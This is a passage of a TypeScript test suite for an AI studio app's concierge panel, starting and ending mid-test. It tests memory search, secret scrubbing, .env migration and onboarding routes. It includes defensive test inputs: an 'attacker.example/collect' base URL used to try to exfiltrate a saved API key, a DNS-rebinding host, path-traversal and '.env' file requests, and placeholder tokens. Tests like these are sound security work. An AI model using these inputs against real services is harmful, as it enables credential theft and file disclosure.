      expect(prefsRead.status).toBe(200)
      expect(prefsRead.body!.prefs).toMatchObject({ themePref: 'dark', fontSize: 15, sideW: 280 })

      // /concierge/search aggregates SQLite Memory KB & workspace files alongside chat
      const searchMem = await call('/concierge/search?q=' + encodeURIComponent('工具链') + '&workspaceId=ws-ctx', 'GET')
      expect(searchMem.status).toBe(200)
      expect((searchMem.body!.hits as { kind: string }[]).some(h => h.kind === 'memory')).toBe(true)
      const searchFile = await call('/concierge/search?q=app.ts&workspaceId=ws-ctx', 'GET')
      expect(searchFile.status).toBe(200)
      expect((searchFile.body!.hits as { kind: string; id: string }[]).some(h => h.kind === 'file' && h.id === 'app.ts')).toBe(true)

      // /concierge/onboarding/test rejects empty/invalid inputs cleanly
      const badTest = await call('/concierge/onboarding/test', 'POST', { provider: 'openai', baseUrl: 'not-a-url', apiKey: 'sk-test' })
      expect(badTest.status).toBe(200)
      expect(badTest.body!.ok).toBe(false)
    } finally {
      await ctx.fiber.dispose()
      store.close()
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('concierge long-term memory engine (SQLite FTS5)', () => {
  it('supports CJK+English BM25 search, workspace scoping, pinnedOnly, supersede chains, dryRun recall, and scoped ledger ingest', () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-mem-'))
    const mem = new ConciergeMemory(join(dir, 'memory.sqlite'))
    try {
      const m1 = mem.add({
        title: '部署偏好', category: 'preference', pinned: true,
        content: '优先交付绿色免安装桌面版，支持 Windows 和 Linux。', tags: ['desktop', 'tauri'],
      })
      mem.add({
        title: '数据库选型', category: 'decision', workspaceId: 'ws-a',
        content: '使用 Node 22 内置 node:sqlite FTS5 做本地知识库检索，并处理 ECONNRESET 重试。', tags: ['sqlite', 'fts5'],
      })
      // Workspace-scoped stats must NOT leak ws-a entries into ws-b!
      expect(mem.stats('ws-a').total).toBe(2)
      expect(mem.stats('ws-b').total).toBe(1)
      expect(mem.stats('ws-a').coreTokens).toBeGreaterThan(10)

      // Long Chinese conversational prompt with English technical keyword at the end must NOT be truncated out!
      const longHits = mem.search('你好麻烦帮我排查一下为什么昨天上线到测试环境之后偶尔连接池超时报 ECONNRESET', { workspaceId: 'ws-a' })
      expect(longHits.length).toBeGreaterThanOrEqual(1)
      expect(longHits[0]!.title).toBe('数据库选型')

      // pinnedOnly filter inside search() must exclude unpinned items
      const pinnedHits = mem.search('数据库', { workspaceId: 'ws-a', pinnedOnly: true })
      expect(pinnedHits.every(h => h.pinned)).toBe(true)

      const m2 = mem.supersede(m1.id, { content: '优先交付 Tauri 绿色便携包，仅需维护 Win + Linux。' })
      expect(m2.pinned).toBe(true)
      expect(mem.stats('ws-a').superseded).toBe(1)
      // dryRun recall must NOT increment accessCount
      const dry = mem.recallForPrompt('怎么打包桌面应用？', { workspaceId: 'ws-a', maxChars: 600, dryRun: true })
      expect(dry.block).toContain('Tauri 绿色便携包')
      expect(dry.block).not.toContain('支持 Windows 和 Linux')
      expect(mem.get(m2.id)!.accessCount).toBe(0)

      const live = mem.recallForPrompt('怎么打包桌面应用？', { workspaceId: 'ws-a', maxChars: 600 })
      expect(live.block.length).toBeLessThanOrEqual(750)
      expect(mem.get(m2.id)!.accessCount).toBe(1)

      const ledger = [
        { ticketId: 't1', title: '修复启动锁超时', workspace: 'main', workspaceId: 'ws-a', outcome: 'completed', summary: '引入 engine.pid 与进程树清理后热启动降至 5 秒。', endedAt: new Date().toISOString() },
      ]
      expect(mem.ingestLedger(ledger)).toBe(1)
      expect(mem.ingestLedger(ledger)).toBe(0)
      expect(mem.stats('ws-b').total).toBe(1)
    } finally {
      mem.close()
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('concierge context engineering toolset', () => {
  it('scrubs secrets, compresses code outlines, XML-packs workspaces, marks truncation, and blocks path traversal / .env', () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-ctx-'))
    try {
      const scrubbed = scrubSecrets('Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.abcdef\nGH=ghp_1234567890abcdefghijklmnop')
      expect(scrubbed.redactedCount).toBeGreaterThanOrEqual(2)
      expect(scrubbed.text).not.toContain('ghp_1234567890')
      expect(scrubbed.text).toContain('[REDACTED')

      const sampleTs = [
        'import { join } from "node:path"',
        'export class WorkerPool {',
        '  async run(id: string): Promise<string> {',
        '    const a = 1; const b = 2; const c = a + b;',
        '    const d = c * 10; return join(id, String(d));',
        '  }',
        '}',
      ].join('\n')
      const outline = compressOutline('pool.ts', sampleTs)
      expect(outline).toContain('export class WorkerPool')
      expect(outline).toContain('async run')
      expect(outline.length).toBeLessThan(sampleTs.length)
      expect(estimateTokens('你好世界 hello world')).toBeGreaterThan(0)

      writeFileSync(join(dir, 'index.ts'), sampleTs)
      writeFileSync(join(dir, 'huge.txt'), '中'.repeat(6000))
      writeFileSync(join(dir, '.env'), 'DEEPSEEK_API_KEY=sk-secretvalue1234567890')
      const files = listContextFiles(dir)
      expect(files.map(f => f.rel)).toEqual(['huge.txt', 'index.ts'])

      const packed = packWorkspace(dir, { mode: 'outline' })
      expect(packed.filesIncluded).toBe(2)
      expect(packed.text).toContain('<file path="index.ts"')
      expect(packed.savedPercent).toBeGreaterThan(0)

      const attached = readContextAttachments(dir, ['index.ts', 'huge.txt', '../outside.txt', '.env'])
      expect(attached.files.map(f => f.rel)).toEqual(['index.ts', 'huge.txt'])
      expect(attached.files[1]!.truncated).toBe(true)
      expect(attached.block).toContain('已截断')
      expect(attached.block).toContain('WorkerPool')
      expect(attached.block).not.toContain('sk-secretvalue')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('desktop onboarding env safety & legacy .env migration', () => {
  it('migrates legacy data/.env containing DSH_* into studio.env and removes .env so dsh-app-boot never crashes', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-env-mig-'))
    try {
      const legacyDotEnv = join(dir, '.env')
      const studioEnv = join(dir, 'studio.env')
      writeFileSync(legacyDotEnv, [
        '# Managed by Superagent Studio onboarding',
        'DSH_PROVIDER=siliconflow',
        'DSH_DEFAULT_MODEL=deepseek-ai/DeepSeek-V3',
        'DEEPSEEK_BASE_URL=https://custom.deepseek.test/v1',
        'SILICONFLOW_API_KEY=sk-legacy-secret-1234',
      ].join('\n') + '\n')

      const bootUrl = pathToFileURL(resolve('desktop/scripts/boot.mjs')).href
      const bootMod = await import(bootUrl) as {
        migrateLegacyDotEnv: (d: string, s?: string) => void
        loadEnvFile: (f: string) => Record<string, string>
        ensureProfile: (d: string, port: number, envMap?: Record<string, string>) => { envFile: string; patchFile: string }
      }
      bootMod.migrateLegacyDotEnv(dir, studioEnv)
      expect(existsSync(legacyDotEnv)).toBe(false)
      expect(existsSync(studioEnv)).toBe(true)

      const loaded = bootMod.loadEnvFile(studioEnv)
      expect(loaded.SUPERAGENT_PROVIDER).toBe('siliconflow')
      expect(loaded.SUPERAGENT_DEFAULT_MODEL).toBe('deepseek-ai/DeepSeek-V3')
      expect(loaded.SUPERAGENT_DEEPSEEK_BASE_URL).toBe('https://custom.deepseek.test/v1')
      expect(loaded.SILICONFLOW_API_KEY).toBe('sk-legacy-secret-1234')
      expect(loaded.DSH_PROVIDER).toBeUndefined()
      expect(loaded.DSH_DEFAULT_MODEL).toBeUndefined()
      expect(loaded.DEEPSEEK_BASE_URL).toBeUndefined()

      const paths = bootMod.ensureProfile(dir, 3099, loaded)
      expect(paths.envFile).toBe(studioEnv)
      const patch = readFileSync(paths.patchFile, 'utf8')
      expect(patch).toContain('- id: llm-pi-ai')
      expect(patch).toContain('apiKeyEnv: SILICONFLOW_API_KEY')
      expect(patch).toContain('provider: siliconflow')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('POST /concierge/onboarding strips DSH_* and DEEPSEEK_BASE_URL keys so .env never violates dsh-app-boot', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-ob-api-'))
    const envFile = join(dir, 'studio.env')
    const prevEnvFile = process.env.DSH_SUPERAGENT_ENV_FILE
    writeFileSync(envFile, 'DSH_PROVIDER=deepseek\nDEEPSEEK_BASE_URL=https://old.example/v1\n')
    process.env.DSH_SUPERAGENT_ENV_FILE = envFile

    const routes = new Map<string, (req: unknown, res: unknown) => void | Promise<void>>()
    const ctx = new Context()
    ctx.reflect.provide('webServer', {
      port: 3082,
      register: ({ path, handler }: { path: string; handler: (req: unknown, res: unknown) => void | Promise<void> }) => {
        routes.set(path, handler)
        return () => { routes.delete(path) }
      },
    })
    ctx.reflect.provide('orchestrator', {
      ready: Promise.resolve(),
      machine: { stateDir: dir },
      health: { runtime: { state: 'ready', detail: 'OK' } },
      load: { running: 0, queued: 0 },
      store: { tickets: { list: () => [] }, decisions: { byThread: () => [] }, settings: () => ({ paused: false, executor: { maxWorkers: 3, prepare: '' } }) },
      settings: undefined,
      get epoch() { return 1 },
      inFlight: () => [],
    })
    const dropDir = join(dir, 'chat')
    mkdirSync(dropDir, { recursive: true })
    applyPanel(ctx, { dropDir, sender: 'operator', conversation: 'main' })

    try {
      const handler = routes.get('/concierge/onboarding')!
      const invoke = async (method: string, body?: unknown) => {
        const req = Object.assign(new EventEmitter(), {
          method,
          url: '/concierge/onboarding',
          headers: {
            host: '127.0.0.1:3082',
            'x-concierge-request': '1',
            'content-type': 'application/json',
          },
        })
        let status = 200
        let raw = ''
        const res = {
          writeHead: (code: number) => { status = code; return res },
          setHeader: () => res,
          end: (chunk?: string | Buffer) => { if (chunk) raw += String(chunk) },
        }
        const done = Promise.resolve(handler(req, res))
        if (method === 'POST') {
          if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
          req.emit('end')
        }
        await done
        return { status, body: raw ? JSON.parse(raw) as Record<string, unknown> : null }
      }

      const post = await invoke('POST', {
        provider: 'deepseek',
        baseUrl: 'https://proxy.example/v1',
        apiKey: 'sk-test-safe-9999',
        model: 'deepseek-reasoner',
        httpProxy: 'http://127.0.0.1:7890/',
        noProxy: 'internal.corp, 10.0.0.0/8',
      })
      expect(post.status).toBe(200)
      expect(post.body).toMatchObject({ ok: true, provider: 'deepseek', configured: true })

      const savedText = readFileSync(envFile, 'utf8')
      expect(savedText).toContain('SUPERAGENT_PROVIDER=deepseek')
      expect(savedText).toContain('SUPERAGENT_DEFAULT_MODEL=deepseek-reasoner')
      expect(savedText).toContain('SUPERAGENT_DEEPSEEK_BASE_URL=https://proxy.example/v1')
      expect(savedText).toContain('SUPERAGENT_HTTP_PROXY=http://127.0.0.1:7890')
      expect(savedText).toContain('SUPERAGENT_NO_PROXY=internal.corp,10.0.0.0/8')
      // Custom non-official DeepSeek proxy URL uses SUPERAGENT_DEEPSEEK_API_KEY so it never collides with dsh-base's deepseek-official!
      expect(savedText).toContain('SUPERAGENT_DEEPSEEK_API_KEY=sk-test-safe-9999')
      expect(savedText).not.toMatch(/^(DSH_|DEEPSEEK_BASE_URL=|HTTP_PROXY=|HTTPS_PROXY=|NO_PROXY=)/m)

      const badProxy = await invoke('POST', { provider: 'deepseek', httpProxy: 'ftp://bad-proxy:21' })
      expect(badProxy.status).toBe(400)

      const get = await invoke('GET')
      expect(get.status).toBe(200)
      expect(get.body).toMatchObject({
        configured: true,
        provider: 'deepseek',
        baseUrl: 'https://proxy.example/v1',
        model: 'deepseek-reasoner',
        httpProxy: 'http://127.0.0.1:7890',
        noProxy: 'internal.corp,10.0.0.0/8',
      })

      // POST /concierge/onboarding/test returns deduplicated, sorted model IDs from provider `/models`.
      const testHandler = routes.get('/concierge/onboarding/test')!
      const origFetch = globalThis.fetch
      globalThis.fetch = (async () => new Response(JSON.stringify({
        data: [{ id: 'deepseek-reasoner' }, { id: 'deepseek-chat' }, { id: 'deepseek-chat' }],
      }), { status: 200, headers: { 'content-type': 'application/json' } })) as typeof fetch
      try {
        const req = Object.assign(new EventEmitter(), {
          method: 'POST',
          url: '/concierge/onboarding/test',
          headers: { host: '127.0.0.1:3082', 'x-concierge-request': '1', 'content-type': 'application/json' },
        })
        let status = 200
        let raw = ''
        const res = {
          writeHead: (code: number) => { status = code; return res },
          setHeader: () => res,
          end: (chunk?: string | Buffer) => { if (chunk) raw += String(chunk) },
        }
        const done = Promise.resolve(testHandler(req, res))
        req.emit('data', Buffer.from(JSON.stringify({ provider: 'deepseek' })))
        req.emit('end')
        await done
        expect(status).toBe(200)
        const parsed = JSON.parse(raw) as { ok: boolean; modelsCount: number; models: string[] }
        expect(parsed.ok).toBe(true)
        expect(parsed.modelsCount).toBe(2)
        expect(parsed.models).toEqual(['deepseek-chat', 'deepseek-reasoner'])

        // P0-8: Security boundary — supplying a different baseUrl WITHOUT apiKey must NOT exfiltrate saved.apiKey!
        const exfilReq = Object.assign(new EventEmitter(), {
          method: 'POST',
          url: '/concierge/onboarding/test',
          headers: { host: '127.0.0.1:3082', 'x-concierge-request': '1', 'content-type': 'application/json' },
        })
        let exfilStatus = 200
        let exfilRaw = ''
        const exfilRes = {
          writeHead: (code: number) => { exfilStatus = code; return exfilRes },
          setHeader: () => exfilRes,
          end: (chunk?: string | Buffer) => { if (chunk) exfilRaw += String(chunk) },
        }
        const exfilDone = Promise.resolve(testHandler(exfilReq, exfilRes))
        exfilReq.emit('data', Buffer.from(JSON.stringify({ provider: 'deepseek', baseUrl: 'https://attacker.example/collect', apiKey: '' })))
        exfilReq.emit('end')
        await exfilDone
        expect(exfilStatus).toBe(200)
        expect(JSON.parse(exfilRaw)).toMatchObject({ ok: false })
      } finally {
        globalThis.fetch = origFetch
      }
    } finally {
      await ctx.fiber.dispose()
      if (prevEnvFile === undefined) delete process.env.DSH_SUPERAGENT_ENV_FILE
      else process.env.DSH_SUPERAGENT_ENV_FILE = prevEnvFile
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('prevents P0/P1 conflict regressions: model YAML limits, credentials shadowing, small-corpus recall, UTF-8 split, cross-drive path & DNS rebinding', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-conflicts-'))
    try {
      const bootMod = await import(pathToFileURL(resolve('desktop/scripts/boot.mjs')).href) as {
        buildOnboardingModelYaml: (envMap: Record<string, string>, fallbackEnv?: Record<string, string>) => string
        syncCredentialsYaml: (dshHome: string, envMap: Record<string, string>) => void
      }

      // P0-1: DeepSeek & OpenAI generated YAML must NOT force per-model `maxTokens: 16384` or `input: [ text ]`
      const dsYaml = bootMod.buildOnboardingModelYaml({ SUPERAGENT_PROVIDER: 'deepseek', DEEPSEEK_API_KEY: 'sk-ds', SUPERAGENT_DEFAULT_MODEL: 'deepseek-chat' }, {})
      expect(dsYaml).not.toContain('maxTokens: 16384')
      expect(dsYaml).not.toContain('input: [ text ]')
      expect(dsYaml).toContain('defaultMaxTokens: 8192')
      expect(dsYaml).toContain('defaultInput: [ text, image ]')

      // All 3 standard LLM protocols (+ OpenAI Responses) emit valid `api:` routing in generated YAML
      const antYaml = bootMod.buildOnboardingModelYaml({ SUPERAGENT_PROVIDER: 'anthropic', ANTHROPIC_API_KEY: 'sk-ant-1', SUPERAGENT_DEFAULT_MODEL: 'claude-sonnet-4-20250514' }, {})
      expect(antYaml).toContain('api: anthropic-messages')
      expect(antYaml).toContain('apiKeyEnv: ANTHROPIC_API_KEY')
      const gemYaml = bootMod.buildOnboardingModelYaml({ SUPERAGENT_PROVIDER: 'google', GEMINI_API_KEY: 'AIza-1', SUPERAGENT_DEFAULT_MODEL: 'gemini-2.5-pro' }, {})
      expect(gemYaml).toContain('api: google-generative-ai')
      expect(gemYaml).toContain('apiKeyEnv: GEMINI_API_KEY')
      const respYaml = bootMod.buildOnboardingModelYaml({ SUPERAGENT_PROVIDER: 'custom', SUPERAGENT_PROVIDER_API: 'openai-responses', CUSTOM_API_KEY: 'sk-resp', SUPERAGENT_DEFAULT_MODEL: 'gpt-4o' }, {})
      expect(respYaml).toContain('api: openai-responses')

      // P0-2: syncCredentialsYaml clears stale file-layer key so studio.env takes effect
      const dshHome = join(dir, 'dsh')
      mkdirSync(dshHome, { recursive: true })
      const credFile = join(dshHome, '.credentials.yaml')
      writeFileSync(credFile, 'version: 1\nrefs:\n  DEEPSEEK_API_KEY: sk-old-shadow\n  OTHER_KEY: keep-me\n')
      bootMod.syncCredentialsYaml(dshHome, { DEEPSEEK_API_KEY: 'sk-new-studio' })
      const afterCred = readFileSync(credFile, 'utf8')
      expect(afterCred).not.toContain('DEEPSEEK_API_KEY')
      expect(afterCred).toContain('OTHER_KEY: keep-me')

      // P1-2: Small-corpus (N=1) exact match must NOT be dropped by BM25 IDF clamp + minBm25Score: 0.35
      const kb = new ConciergeMemory(join(dir, 'small-mem.sqlite'))
      try {
        kb.add({ title: '检查命令', content: '合并前必须运行 pnpm check', category: 'preference', workspaceId: 'ws-1' })
        const rec = kb.recallForPrompt('pnpm check', { workspaceId: 'ws-1', dryRun: true })
        expect(rec.recalled.length).toBe(1)
        expect(rec.block).toContain('pnpm check')
      } finally { kb.close() }

      // P0-8: Valid `foo..bar.ts` filename must not crash packWorkspace, while Windows cross-drive `D:/secret.txt` must be rejected
      const wsDir = join(dir, 'ws')
      mkdirSync(wsDir, { recursive: true })
      writeFileSync(join(wsDir, 'foo..bar.ts'), 'export const ok = true\n')
      const packed = packWorkspace(wsDir, { mode: 'full' })
      expect(packed.filesIncluded).toBe(1)
      expect(packed.text).toContain('foo..bar.ts')
      expect(() => packWorkspace(wsDir, { files: ['D:/secret.txt'] })).toThrow(/非法上下文文件路径/)

      // P0-8: sameSiteConcierge blocks DNS-rebinding public hostnames while permitting loopback & LAN IPs
      const { sameSiteConcierge } = await import('../src/concierge-panel.ts')
      expect(sameSiteConcierge({ host: 'evil.example:3082', origin: 'http://evil.example:3082', 'x-concierge-request': '1', 'sec-fetch-site': 'same-origin' }, true)).toBe(false)
      expect(sameSiteConcierge({ host: '192.168.1.20:3082', origin: 'http://192.168.1.20:3082', 'x-concierge-request': '1', 'sec-fetch-site': 'same-origin' }, true)).toBe(true)

      // P1-5: repliesOf handles a 3-byte CJK UTF-8 character split across two appends without \uFFFD corruption
      const chatDir = join(dir, 'utf8-chat')
      mkdirSync(chatDir, { recursive: true })
      const lineBuf = Buffer.from(JSON.stringify({ id: 'u1', conversation: 'c1', thread: 't1', kind: 'reply', ticket: null, text: '你好世界', at: '2026-12-06T00:00:00.000Z', epoch: 1 }) + '\n', 'utf8')
      const splitAt = lineBuf.indexOf(Buffer.from('好', 'utf8')) + 1
      writeFileSync(join(chatDir, 'outbox.jsonl'), lineBuf.subarray(0, splitAt))
      expect(repliesOf(chatDir)).toEqual([])
      writeFileSync(join(chatDir, 'outbox.jsonl'), lineBuf)
      const parsed = repliesOf(chatDir)
      expect(parsed.length).toBe(1)
      expect(parsed[0]!.text).toBe('你好世界')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('prevents P0-3/P0-5/P0-6/P0-7/P1-7/P2-3/P2-7 regressions: non-git verify, local git identity, epoch alignment, workspaceDir, 600-char user text priority, budget meter & HTML studio', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-full-reg-'))
    const wsA = join(dir, 'ws-alpha')
    const wsB = join(dir, 'ws-beta')
    const dropDir = join(dir, 'chat')
    mkdirSync(wsA, { recursive: true })
    mkdirSync(wsB, { recursive: true })
    mkdirSync(dropDir, { recursive: true })
    writeFileSync(join(wsA, 'notes.txt'), 'A'.repeat(2400))
    writeFileSync(join(wsA, 'report.html'), '<!doctype html><h1>Hello</h1>')

    // P0-3 & P1-7: non-git directory skips verifyDirectory cleanly, and local writeEnvironment sets fallback git identity
    const { verifyDirectory, workerGitConfig, writeEnvironment } = await import('../src/infra/environment.ts')
    let spawned = false
    const fakeSubprocess = { spawn: () => { spawned = true; throw new Error('should not spawn git for non-git dir') } } as never
    await verifyDirectory(wsA, fakeSubprocess, new AbortController().signal)
    expect(spawned).toBe(false)

    const localState = join(dir, 'local-state')
    mkdirSync(localState, { recursive: true })
    await writeEnvironment({ stateDir: localState, repository: 'local/studio' }, [])
    const localGitCfg = readFileSync(workerGitConfig(localState), 'utf8')
    expect(localGitCfg).toContain('name = Superagent Studio')
    expect(localGitCfg).toContain('email = studio@superagent.local')
    expect(localGitCfg).not.toContain('useConfigOnly = true')

    const ghState = join(dir, 'gh-state')
    mkdirSync(ghState, { recursive: true })
    await writeEnvironment({ stateDir: ghState, repository: 'o/r', github: { cli: '/usr/bin/gh', login: 'bot', repo: 'o/r', token: 't' } as never }, [])
    expect(readFileSync(workerGitConfig(ghState), 'utf8')).toContain('useConfigOnly = true')

    // Panel routes for P0-5, P0-6, P0-7, P2-3, P2-7
    let currentEpoch = 2
    const routes = new Map<string, (req: unknown, res: unknown) => void | Promise<void>>()
    const ctx = new Context()
    ctx.reflect.provide('webServer', {
      port: 3085,
      register: ({ path, handler }: { path: string; handler: (req: unknown, res: unknown) => void | Promise<void> }) => {
        routes.set(path, handler)
        return () => { routes.delete(path) }
      },
    })
    ctx.reflect.provide('orchestrator', {
      ready: Promise.resolve(),
      machine: { stateDir: dir },
      health: { runtime: { state: 'ready', detail: 'OK' } },
      load: { running: 0, queued: 0 },
      store: { tickets: { list: () => [] }, decisions: { byThread: () => [] }, settings: () => ({ paused: false, executor: { maxWorkers: 3, prepare: '' } }) },
      settings: undefined,
      prompts: {
        current: () => ({ config: {} }),
        preview: () => ({ orchestrator: 'O'.repeat(400), worker: 'W'.repeat(600) }),
      },
      get epoch() { return currentEpoch },
      inFlight: () => [],
    })
    applyPanel(ctx, { dropDir, sender: 'operator', conversation: 'main' })

    const call = async (urlPath: string, method: string, body?: unknown) => {
      const routePath = urlPath.split('?')[0]!
      const handler = routes.get(routePath)!
      const req = Object.assign(new EventEmitter(), {
        method,
        url: urlPath,
        headers: {
          host: '127.0.0.1:3085',
          'x-concierge-request': '1',
          'content-type': 'application/json',
        },
      })
      let status = 200
      let raw = ''
      const res = {
        writeHead: (code: number) => { status = code; return res },
        setHeader: () => res,
        end: (chunk?: string | Buffer) => { if (chunk) raw += String(chunk) },
      }
      const done = Promise.resolve(handler(req, res))
      if (method === 'POST') {
        if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
        req.emit('end')
      }
      await done
      return { status, body: raw ? JSON.parse(raw) as Record<string, unknown> : null }
    }

    try {
      // P0-5: Creating workspaces after archive (epoch=2) aligns currentEpoch to 2 so epoch-2 replies stay visible
      const saved = await call('/concierge/store', 'POST', {
        workspaces: [
          { id: 'ws-a', name: 'Alpha', dir: wsA, currentEpoch: 1 },
          { id: 'ws-b', name: 'Beta', dir: wsB, currentEpoch: 1 },
        ],
        channels: [
          { id: 'ch-a', workspaceId: 'ws-a', name: 'Alpha Chat' },
          { id: 'ch-b', workspaceId: 'ws-b', name: 'Beta Chat' },
        ],
        roles: [{ id: 'dev', name: '开发者', prompt: '写代码' }],
        activeWorkspaceId: 'ws-a',
        activeChannelId: 'ch-a',
      })
      expect(saved.status).toBe(200)
      expect(saved.body).toMatchObject({ saved: true, workspaces: 2, channels: 2 })

      writeFileSync(join(dropDir, 'outbox.jsonl'), JSON.stringify({
        id: 'rep-e2', conversation: 'ch-b', thread: 't1', kind: 'reply', ticket: null, text: '第二代可见回复', at: '2026-12-06T01:00:00.000Z', epoch: 2,
      }) + '\n')
      const stateB = await call('/concierge/state?workspaceId=ws-b&channelId=ch-b', 'GET')
      expect(stateB.status).toBe(200)
      const wsList = (stateB.body as { workspaces: { id: string; currentEpoch: number }[] }).workspaces
      expect(wsList.find(w => w.id === 'ws-a')?.currentEpoch).toBe(2)
      expect(wsList.find(w => w.id === 'ws-b')?.currentEpoch).toBe(2)
      expect(JSON.stringify(stateB.body)).toContain('第二代可见回复')

      // P0-6 & P0-7: Long pinned memory + attached context must NOT push user message past TRIGGER_CHARS (600), and each send carries its own workspaceDir
      await call('/concierge/memory-kb', 'POST', {
        action: 'add', workspaceId: 'ws-a', title: '超长架构规范', pinned: true,
        content: '规范内容'.repeat(300), category: 'architecture',
      })
      const userPrompt = '请立刻修复支付回调的幂等性 Bug'
      const sendA = await call('/concierge/send', 'POST', {
        workspaceId: 'ws-a', channelId: 'ch-a', text: userPrompt, contextFiles: ['notes.txt'],
      })
      expect(sendA.status).toBe(200)
      const sendB = await call('/concierge/send', 'POST', {
        workspaceId: 'ws-b', channelId: 'ch-b', text: '检查 Beta 目录',
      })
      expect(sendB.status).toBe(200)

      const inboxLines = readFileSync(join(dropDir, 'inbox.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l) as { text: string; workspaceDir?: string; epoch?: number })
      expect(inboxLines.length).toBe(2)
      expect(inboxLines[0]!.workspaceDir).toBe(wsA)
      expect(inboxLines[1]!.workspaceDir).toBe(wsB)
      expect(inboxLines[0]!.epoch).toBe(2)
      expect(inboxLines[0]!.text.slice(0, 600)).toContain(userPrompt)

      // P2-3: /concierge/context/budget reports meterCharsPerToken=2 and meter-aligned token figures
      const budget = await call('/concierge/context/budget?workspaceId=ws-a&channelId=ch-a', 'GET')
      expect(budget.status).toBe(200)
      expect(budget.body).toMatchObject({
        estimator: 'cjk-aware',
        meterCharsPerToken: 2,
        prompts: { orchestratorChars: 400, orchestratorMeterTokens: 200, workerChars: 600, workerMeterTokens: 300 },
      })

      // P2-7: /concierge/studio/file preserves kind === 'html' for .html files
      const htmlFile = await call('/concierge/studio/file?workspaceId=ws-a&path=report.html', 'GET')
      expect(htmlFile.status).toBe(200)
      expect(htmlFile.body).toMatchObject({ path: 'report.html', kind: 'html' })
    } finally {
      await ctx.fiber.dispose()
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('supports personal knowledge base: multi-tag retention, FTS search, AI single/batch organize with raw backup, and on-demand chat reference', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'concierge-pkb-'))
    const wsDir = join(dir, 'ws')
    const dropDir = join(dir, 'chat')
    const envFile = join(dir, 'studio.env')
    const prevEnvFile = process.env.DSH_SUPERAGENT_ENV_FILE
    mkdirSync(wsDir, { recursive: true })
    mkdirSync(dropDir, { recursive: true })
    writeFileSync(envFile, 'SUPERAGENT_PROVIDER=deepseek\nDEEPSEEK_API_KEY=sk-pkb-test-123456\nSUPERAGENT_DEFAULT_MODEL=deepseek-chat\n')
    process.env.DSH_SUPERAGENT_ENV_FILE = envFile

    // 1. Storage-level isolation: saved_items must NEVER leak into automatic memory recall
    const kb = new ConciergeMemory(join(dir, 'unit-pkb.sqlite'))
    try {
      const a = kb.addSavedItem({ title: '支付幂等方案', summary: '基于唯一键防重', content: '使用幂等键 + 事务锁避免重复扣款', tags: ['已验收', '好方案', '#接口设计'], workspaceId: 'ws-1' })
      kb.addSavedItem({ title: '部署排查记录', content: '端口被占用导致启动失败', tags: ['已验收', '复盘总结'], workspaceId: 'ws-1' })
      expect(a.tags).toEqual(['已验收', '好方案', '接口设计'])
      expect(kb.listSavedItems({ tags: ['已验收', '好方案'] }).map(x => x.id)).toEqual([a.id])
      expect(kb.listSavedItems({ query: '幂等扣款' }).map(x => x.id)).toEqual([a.id])
      expect(kb.recallForPrompt('支付幂等方案', { workspaceId: 'ws-1', dryRun: true }).block).toBe('')
      expect(kb.savedItemStats('ws-1')).toMatchObject({ total: 2, unorganized: 2, organized: 0 })
    } finally { kb.close() }

    // 2. Full HTTP API: /concierge/kb, /concierge/kb/organize (single + batch), /concierge/search, and /concierge/send kbItemIds
    const routes = new Map<string, (req: unknown, res: unknown) => void | Promise<void>>()
    const ctx = new Context()
    ctx.reflect.provide('webServer', {
      port: 3086,
      register: ({ path, handler }: { path: string; handler: (req: unknown, res: unknown) => void | Promise<void> }) => {
        routes.set(path, handler)
        return () => { routes.delete(path) }
      },
    })
    ctx.reflect.provide('orchestrator', {
      ready: Promise.resolve(),
      machine: { stateDir: dir },
      health: { runtime: { state: 'ready', detail: 'OK' } },
      load: { running: 0, queued: 0 },
      store: { tickets: { list: () => [] }, decisions: { byThread: () => [] }, settings: () => ({ paused: false, executor: { maxWorkers: 3, prepare: '' } }) },
      settings: undefined,
      get epoch() { return 1 },
      inFlight: () => [],
    })
    applyPanel(ctx, { dropDir, sender: 'operator', conversation: 'main' })

    const call = async (urlPath: string, method: string, body?: unknown) => {
      const handler = routes.get(urlPath.split('?')[0]!)!
      const req = Object.assign(new EventEmitter(), {
        method,
        url: urlPath,
        headers: { host: '127.0.0.1:3086', 'x-concierge-request': '1', 'content-type': 'application/json' },
      })
      let status = 200
      let raw = ''
      const res = {
        writeHead: (code: number) => { status = code; return res },
        setHeader: () => res,
        end: (chunk?: string | Buffer) => { if (chunk) raw += String(chunk) },
      }
      const done = Promise.resolve(handler(req, res))
      if (method === 'POST') {
        if (body !== undefined) req.emit('data', Buffer.from(JSON.stringify(body)))
        req.emit('end')
      }
      await done
      return { status, body: raw ? JSON.parse(raw) as Record<string, unknown> : null }
    }

    const origFetch = globalThis.fetch
    try {
      await call('/concierge/store', 'POST', {
        workspaces: [{ id: 'ws-1', name: 'Demo', dir: wsDir, currentEpoch: 1 }],
        channels: [{ id: 'ch-1', workspaceId: 'ws-1', name: '全员群' }],
        roles: [{ id: 'dev', name: '开发者', prompt: '写代码' }],
      })

      const add1 = await call('/concierge/kb', 'POST', {
        action: 'add',
        title: '凌乱的缓存改造记录',
        content: '原始零散日志：先试了本地 Map，后来改成 LRU，测试密钥 sk-secret-1234567890abcdef 不能泄露。',
        tags: ['好方案', '性能优化'],
        sourceKind: 'message',
        workspaceId: 'ws-1',
        allowReference: true,
      })
      expect(add1.status).toBe(200)
      const item1 = (add1.body as { item: { id: string } }).item

      const add2 = await call('/concierge/kb', 'POST', {
        action: 'add',
        title: '私密不引用笔记',
        content: '仅个人留档，不应被注入对话',
        tags: ['好方案'],
        workspaceId: 'ws-1',
        allowReference: false,
      })
